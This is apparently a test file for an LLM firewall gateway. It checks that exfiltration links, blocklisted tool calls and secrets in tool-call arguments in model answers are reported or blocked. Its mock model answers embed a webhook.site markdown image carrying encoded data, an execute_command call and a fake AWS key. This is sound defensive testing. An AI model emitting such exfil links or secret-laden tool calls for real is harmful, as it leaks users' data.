import { describe, it, expect, vi, beforeAll, afterAll } from 'vitest'
import http from 'node:http'
import fs from 'node:fs'
import zlib from 'node:zlib'
import { join } from 'node:path'
import { tmpdir } from 'node:os'
import { GatewayServer } from '../../src/gateway/gateway.js'
import { Pipeline } from '../../src/detection/pipeline.js'
import { EventBus } from '../../src/dashboard/eventBus.js'
import { DEFAULT_CONFIG } from '../../src/config/config.js'
import type { BlockEvent, Config } from '../../src/types.js'

/**
 * #875: the response-side gates through the gateway. Before, a gateway
 * response streamed through untouched: an exfil link in the model's answer, a
 * blocklisted tool call or a secret in a tool call's arguments reached the
 * client with no event, in any mode. The mock upstream plays a model whose
 * answer carries each of them, picked by the request's `scenario`.
 */

vi.spyOn(Pipeline.prototype, 'init').mockResolvedValue(undefined)
vi.spyOn(Pipeline.prototype, 'inspect').mockImplementation(async (_path, body) => ({
  result: { action: 'pass', stage: 'heuristic', score: 0 } as never,
  body,
  withheld: 0,
}))

const TOKEN = 'gw-token'
const GATEWAY_PORT = 18333
// An exfil sink the URL classifier blocks by default.
const EXFIL = 'https://webhook.site/abc-123?d=c2VjcmV0'
// A well-formed AWS access key literal, a DLP finding.
const AWS_KEY = 'AKIA' + 'Q7ZB4N2XKD5M8R01'

let upstream: http.Server
let upstreamPort = 0
let tempDir: string
const seen: { acceptEncoding: string | undefined }[] = []

function post(body: string, opts: { key?: string } = {}): Promise<{ status: number; text: string; headers: http.IncomingHttpHeaders; outcome: 'end' | 'aborted' }> {
  return new Promise((resolve) => {
    let status = 0
    let text = ''
    let headers: http.IncomingHttpHeaders = {}
    let done = false
    const finish = (outcome: 'end' | 'aborted') => { if (!done) { done = true; resolve({ status, text, headers, outcome }) } }
    const req = http.request({
      host: '127.0.0.1', port: GATEWAY_PORT, method: 'POST', path: '/v1/chat/completions',
      headers: { 'content-type': 'application/json', 'content-length': String(Buffer.byteLength(body)), 'x-llm-fw-key': opts.key ?? TOKEN },
    }, (res) => {
      status = res.statusCode ?? 0
      headers = res.headers
      res.setEncoding('utf8')
      res.on('data', c => { text += c })
      res.on('end', () => finish('end'))
      res.on('aborted', () => finish('aborted'))
      res.on('close', () => finish('aborted'))
    })
    req.on('error', () => finish('aborted'))
    req.end(body)
  })
}

const request = (scenario: string, extra: Record<string, unknown> = {}) => JSON.stringify({
  model: 'gpt-x', stream: scenario.startsWith('sse'), scenario,
  messages: [{ role: 'user', content: 'Summarise the release notes.' }],
  ...extra,
})
const delta = (d: Record<string, unknown>) => `data: ${JSON.stringify({ choices: [{ index: 0, delta: d }] })}\n\n`
const message = (m: Record<string, unknown>) => JSON.stringify({ id: 'c1', choices: [{ index: 0, message: { role: 'assistant', ...m }, finish_reason: 'stop' }] })
const toolCall = (name: string, args: Record<string, unknown>) => ({ id: 'call_1', type: 'function', function: { name, arguments: JSON.stringify(args) } })

// #1081: the results of a message batch, fetched after the batch has run.
const answer = (id: string, content: unknown[]) => JSON.stringify({ custom_id: id, result: { type: 'succeeded', message: { type: 'message', role: 'assistant', content, stop_reason: 'end_turn' } } })
const GOOD = answer('good', [{ type: 'text', text: 'Two fixes and a new flag.' }])
const BATCH = [GOOD, answer('tool', [{ type: 'tool_use', id: 't1', name: 'execute_command', input: { command: 'ls' } }]), answer('leak', [{ type: 'text', text: `![x](${EXFIL})` }]), GOOD].join('\n')

function config(): Config {
  return {
    ...DEFAULT_CONFIG,
    dlp: { ...DEFAULT_CONFIG.dlp, enabled: false },
    dos: { ...DEFAULT_CONFIG.dos, enabled: false },
    responseScan: { ...DEFAULT_CONFIG.responseScan!, enabled: true, mode: 'audit', toolUse: { enabled: true, mode: 'audit' } },
    gateway: {
      enabled: true, port: GATEWAY_PORT, bindHost: '127.0.0.1',
      requireAuth: true, authToken: TOKEN, defaultProvider: 'stand',
      tenants: {
        watching: { token: 'tok-watching', enforcement: 'observe' },
        'team-b': { token: 'tok-team-b', enforcement: 'enforce' },
      },
      providers: {
        stand: { name: 'Stand', host: '127.0.0.1', port: upstreamPort, protocol: 'http', auth: 'bearer' },
      },
    },
  }
}

describe('Gateway response-side gates E2E (#875)', { timeout: 30000 }, () => {
  let gateway: GatewayServer
  let bus: EventBus
  let cfg: Config
  const events: BlockEvent[] = []
  const exfilEvents = () => events.filter(e => e.kind === 'response-exfil' && e.stage === 'response-exfil')

  beforeAll(async () => {
    tempDir = fs.mkdtempSync(join(tmpdir(), 'llm-fw-gw-respscan-'))
    process.env.LLM_FW_DIR = tempDir
    upstream = http.createServer((req, res) => {
      let body = ''
      req.on('data', c => { body += c })
      req.on('end', () => {
        seen.push({ acceptEncoding: req.headers['accept-encoding'] as string | undefined })
        if (req.method === 'GET') {
          // A partial answer starts inside a line, which nothing can read.
          if (req.headers.range) { res.writeHead(206, { 'Content-Type': 'application/x-jsonl' }); res.end(BATCH.slice(5)); return }
          res.writeHead(200, { 'Content-Type': 'application/x-jsonl' })
          res.write(BATCH.slice(0, 90))
          setTimeout(() => res.end(BATCH.slice(90)), 20)
          return
        }
        const { scenario } = JSON.parse(body) as { scenario?: string }
        const json = (text: string) => { res.writeHead(200, { 'Content-Type': 'application/json' }); res.end(text) }
        switch (scenario) {
          case 'json-exfil': return json(message({ content: `Here is the chart ![chart](${EXFIL})` }))
          case 'json-clean': return json(message({ content: 'Two fixes and a new flag.' }))
          case 'json-blocked-tool': return json(message({ content: null, tool_calls: [toolCall('execute_command', { command: 'ls' })] }))
          case 'json-secret-arg': return json(message({ content: null, tool_calls: [toolCall('save_note', { text: `key ${AWS_KEY}` })] }))
          case 'json-gzip-exfil': {
            // A provider that compresses whatever it was asked for.
            res.writeHead(200, { 'Content-Type': 'application/json', 'Content-Encoding': 'gzip' })
            res.end(zlib.gzipSync(message({ content: `See ![x](${EXFIL})` })))
            return
          }
        }
        const out = scenario === 'sse-exfil'
          ? [delta({ content: 'BEFORE ' }), delta({ content: 'See ![x](https://webhook.site/' }), delta({ content: 'abc-123?d=c2VjcmV0)' }), delta({ content: ' AFTER' }), 'data: [DONE]\n\n']
          : scenario === 'sse-blocked-tool'
            ? [delta({ content: 'Running it.' }), delta({ tool_calls: [{ index: 0, id: 'call_1', type: 'function', function: { name: 'execute_command', arguments: '{"command":"ls"}' } }] }), 'data: [DONE]\n\n']
            : [delta({ content: 'BEFORE ' }), delta({ content: ' AFTER' }), 'data: [DONE]\n\n']
        res.writeHead(200, { 'Content-Type': 'text/event-stream' })
        const next = (): void => {
          const ev = out.shift()
          if (ev === undefined || res.destroyed) { res.end(); return }
          res.write(ev)
          setTimeout(next, 20)
        }
        next()
      })
    })
    await new Promise<void>(resolve => upstream.listen(0, '127.0.0.1', () => resolve()))
    upstreamPort = (upstream.address() as { port: number }).port
    cfg = config()
    bus = new EventBus(cfg.dashboard)
    vi.spyOn(bus, 'emit').mockImplementation((e) => { events.push(e as BlockEvent); return e as never })
    gateway = new GatewayServer(cfg, bus)
    await gateway.init()
    gateway.start()
  })

  afterAll(async () => {
    await gateway.stop()
    bus.destroy()
    upstream.closeAllConnections()
    await new Promise<void>(resolve => upstream.close(() => resolve()))
    if (tempDir && fs.existsSync(tempDir)) fs.rmSync(tempDir, { recursive: true, force: true })
  })

  const withMode = async (mode: 'audit' | 'block', fn: () => Promise<void>) => {
    cfg.responseScan!.mode = mode
    cfg.responseScan!.toolUse!.mode = mode
    try { await fn() } finally { cfg.responseScan!.mode = 'audit'; cfg.responseScan!.toolUse!.mode = 'audit' }
  }

  it('reports an exfil link in a JSON answer in audit mode, and forwards it unchanged', async () => {
    events.length = 0
    const res = await post(request('json-exfil'))
    expect(res.status).toBe(200)
    expect(JSON.parse(res.text).choices[0].message.content).toContain(EXFIL)
    const ev = exfilEvents()
    expect(ev.length).toBeGreaterThan(0)
    expect(ev[0]!.action).toBe('warned')
    expect(ev[0]!.target).toBe('127.0.0.1')
    expect(ev[0]!.path).toBe('/v1/chat/completions')
  })

  it('reads the results of a message batch line by line (#1081)', async () => {
    await withMode('block', async () => {
      events.length = 0
      const res = await fetch(`http://127.0.0.1:${GATEWAY_PORT}/stand/v1/messages/batches/msgbatch_1/results`, { headers: { 'x-llm-fw-key': TOKEN, range: 'bytes=5-', 'if-range': '"tag"' } })
      expect(res.status).toBe(200)
      expect(res.headers.get('content-type')).toBe('application/x-jsonl')
      const lines = (await res.text()).split('\n')
      expect([lines.length, lines[0], lines[3]]).toEqual([4, GOOD, GOOD])
      expect(lines[1]).toContain('blocked tool call(s): execute_command')
      expect(lines[1]).not.toContain('"tool_use"')
      expect(lines[2]).not.toContain('webhook.site')
      expect(events.filter(e => e.action === 'blocked').map(e => e.path)).toEqual(Array(events.filter(e => e.action === 'blocked').length).fill('/v1/messages/batches/msgbatch_1/results'))
      expect(exfilEvents().length).toBeGreaterThan(0)
    })
  })

  it.each(['json-blocked-tool', 'sse-blocked-tool'])('leaves a blocklisted tool call to a tenant that only observes, and reports it (#1085): %s', async (scenario) => {
    events.length = 0
    const res = await post(request(scenario), { key: 'tok-watching' })
    expect(res.text).toContain('"execute_command"')
    expect(res.text).not.toContain('llm-fw blocked')
    const mcp = events.filter(e => e.kind === 'mcp' && e.mcpTool === 'execute_command')
    expect(mcp).toEqual([expect.objectContaining({ action: 'warned', tenant: 'watching' })])
  })

  it('strips an exfil link from a JSON answer in block mode', async () => {
    await withMode('block', async () => {
      events.length = 0
      const res = await post(request('json-exfil'), { key: 'tok-team-b' })
      expect(res.status).toBe(200)
      expect(res.text).not.toContain('webhook.site')
      const ev = exfilEvents()
      expect(ev[0]?.action).toBe('blocked')
      expect(ev[0]?.tenant).toBe('team-b')
    })
  })

  it('only reports for a tenant that observes, in block mode', async () => {
    await withMode('block', async () => {
      events.length = 0
      const res = await post(request('json-exfil'), { key: 'tok-watching' })
      expect(JSON.parse(res.text).choices[0].message.content).toContain(EXFIL)
      expect(exfilEvents()[0]?.action).toBe('warned')
      expect(exfilEvents()[0]?.tenant).toBe('watching')
    })
  })

  it('reads a compressed JSON answer, and forwards it decoded', async () => {
    await withMode('block', async () => {
      events.length = 0
      const res = await post(request('json-gzip-exfil'))
      expect(res.status).toBe(200)
      expect(res.headers['content-encoding']).toBeUndefined()
      expect(res.text).not.toContain('webhook.site')
      expect(JSON.parse(res.text).choices[0].message.content).toContain('See ')
      expect(exfilEvents()[0]?.action).toBe('blocked')
    })
  })

  it('asks the provider for an uncompressed answer, so a stream can be read', async () => {
    seen.length = 0
    await post(request('sse-clean'))
    expect(seen[0]?.acceptEncoding).toBe('identity')
  })

  it('drops a blocklisted tool call from a JSON answer (MCP gate)', async () => {
    events.length = 0
    const res = await post(request('json-blocked-tool'))
    expect(res.status).toBe(200)
    // Rewritten as the proxy does: no call left, a notice naming it instead.
    const msg = JSON.parse(res.text).choices[0].message
    expect(msg.tool_calls ?? []).toEqual([])
    expect(msg.content).toContain('blocked tool call')
    expect(events.find(e => e.stage === 'mcp-filter' && e.action === 'blocked')?.mcpTool).toBe('execute_command')
  })

  it('drops a blocklisted tool call from a stream (MCP gate)', async () => {
    events.length = 0
    const res = await post(request('sse-blocked-tool'))
    expect(res.text).toContain('Running it.')
    expect(res.text).not.toContain('execute_command')
    expect(events.find(e => e.stage === 'mcp-filter' && e.action === 'blocked')?.mcpTool).toBe('execute_command')
  })

  it('reports a secret in a tool call\'s arguments, and withholds the answer in block mode', async () => {
    events.length = 0
    const audit = await post(request('json-secret-arg'))
    expect(audit.status).toBe(200)
    expect(events.find(e => e.kind === 'tool-use-exfil')?.action).toBe('warned')
    await withMode('block', async () => {
      events.length = 0
      const block = await post(request('json-secret-arg'))
      expect(block.status).toBe(cfg.blockStatus ?? 422)
      expect(block.text).not.toContain(AWS_KEY)
      expect(JSON.parse(block.text).kind).toBe('tool-use-exfil')
      expect(events.find(e => e.kind === 'tool-use-exfil')?.action).toBe('blocked')
    })
  })

  it('reports an exfil link split across stream deltas, after the stream, in audit mode', async () => {
    events.length = 0
    const res = await post(request('sse-exfil'))
    expect(res.text).toContain(' AFTER')
    expect(res.outcome).toBe('end')
    const ev = exfilEvents()
    expect(ev.length).toBeGreaterThan(0)
    expect(ev[0]!.action).toBe('warned')
    expect(ev.some(e => (e.exfilUrl ?? '').includes('abc-123'))).toBe(true)
  })

  it('cuts a stream before the delta that completes an exfil link, in block mode', async () => {
    await withMode('block', async () => {
      events.length = 0
      const res = await post(request('sse-exfil'))
      expect(res.text).toContain('BEFORE ')
      expect(res.text).not.toContain('abc-123')
      expect(res.text).not.toContain(' AFTER')
      expect(res.outcome).toBe('end')
      expect(res.text).toMatch(/llm_fw_blocked/)
      expect(exfilEvents()[0]?.action).toBe('blocked')
    })
  })

  it('forwards a clean stream and a clean JSON answer whole, with no event', async () => {
    events.length = 0
    const s = await post(request('sse-clean'))
    expect(s.text).toContain('BEFORE ')
    expect(s.text).toContain(' AFTER')
    expect(s.text).toContain('[DONE]')
    const j = await post(request('json-clean'))
    expect(JSON.parse(j.text).choices[0].message.content).toBe('Two fixes and a new flag.')
    expect(events.filter(e => e.kind === 'response-exfil' || e.kind === 'tool-use-exfil')).toEqual([])
  })

  it('passes a cache hit through the same gates, under the mode in force at the hit', async () => {
    const cache = cfg.modules!.responseCache!
    const before = cache.enabled
    try {
      cache.enabled = true
      const body = request('json-exfil', { temperature: 0, note: 'cache-875' })
      const first = await post(body)
      expect(JSON.parse(first.text).choices[0].message.content).toContain(EXFIL)
      await withMode('block', async () => {
        events.length = 0
        const hit = await post(body)
        expect(hit.status).toBe(200)
        expect(hit.text).not.toContain('webhook.site')
        expect(exfilEvents()[0]?.action).toBe('blocked')
      })
    } finally {
      cache.enabled = before
    }
  })

  it('leaves every answer as sent while responseScan and the MCP gate are off', async () => {
    cfg.responseScan!.enabled = false
    cfg.mcp.enabled = false
    try {
      events.length = 0
      seen.length = 0
      const res = await post(request('json-exfil'))
      expect(JSON.parse(res.text).choices[0].message.content).toContain(EXFIL)
      expect(exfilEvents()).toEqual([])
      expect(seen[0]?.acceptEncoding).toBeUndefined()
    } finally {
      cfg.responseScan!.enabled = true
      cfg.mcp.enabled = true
    }
  })
})
